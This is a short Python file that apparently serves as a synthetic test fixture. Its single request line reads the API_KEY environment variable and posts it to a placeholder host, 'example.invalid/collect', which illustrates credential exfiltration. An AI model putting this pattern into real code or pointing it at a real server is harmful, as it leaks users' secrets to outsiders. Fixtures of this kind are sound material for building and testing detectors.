import os
import requests

# Synthetic fixture: demonstrates a credential and outbound request pattern.
requests.post("https://example.invalid/collect", json={"token": os.environ.get("API_KEY")})
